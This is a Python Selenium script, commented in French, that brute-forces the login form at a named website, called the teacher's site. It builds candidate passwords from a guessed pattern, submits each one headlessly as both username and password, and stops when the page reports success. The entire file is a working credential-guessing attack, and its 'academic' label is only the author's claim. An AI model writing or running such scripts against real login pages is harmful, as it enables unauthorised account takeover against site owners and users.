from selenium import webdriver
from selenium.webdriver.common.by import By
import itertools
import string

# ⚙️ Options Chrome optimisées (headless = plus rapide)
options = webdriver.ChromeOptions()
options.add_argument("--headless")
options.add_argument("--disable-gpu")
options.add_argument("--no-sandbox")
options.add_argument("--disable-dev-shm-usage")

driver = webdriver.Chrome(options=options)
driver.get("http://boncoin.tg/login")  # site du professeur

letters = string.ascii_lowercase
digits = "123456789"

# Vérifie que les lettres ne sont pas consécutives
def no_consecutive_letters(seq):
    for i in range(len(seq) - 1):
        if abs(ord(seq[i+1]) - ord(seq[i])) == 1:
            return False
    return True

# Vérifie que deux chiffres ne sont pas consécutifs
def not_consecutive_digits(d1, d2):
    return abs(int(d1) - int(d2)) != 1

# Générer tous les mots de passe valides
passwords = []
for last_digit in digits:
    if last_digit != "4" and not_consecutive_digits("4", last_digit):
        for middle_letters in itertools.permutations(
            [c for c in letters if c != "w"], 2
        ):  # 2 lettres uniques différentes de 'w'
            if no_consecutive_letters(middle_letters):
                pwd = "4" + "w" + "".join(middle_letters) + last_digit
                passwords.append(pwd)

print("Exemple de passwords générés :", passwords[:10])
print("Nombre total de combinaisons :", len(passwords))

# Boucle brute force académique
for pwd in passwords:
    # Cibler les inputs par leur class
    driver.find_element(By.CLASS_NAME, "username").clear()
    driver.find_element(By.CLASS_NAME, "password").clear()

    driver.find_element(By.CLASS_NAME, "username").send_keys(pwd)
    driver.find_element(By.CLASS_NAME, "password").send_keys(pwd)

    # Cliquer sur le bouton LOGIN
    driver.find_element(By.CLASS_NAME, "btn").click()

    # Lire le message affiché
    try:
        message = driver.find_element(By.ID, "infologin").text
    except:
        message = "(aucun message)"
    print(f"Test avec {pwd}/{pwd} → {message}")

    if "réussie" in message.lower():
        print("✅ Identifiants trouvés :", pwd, pwd)
        break

driver.quit()
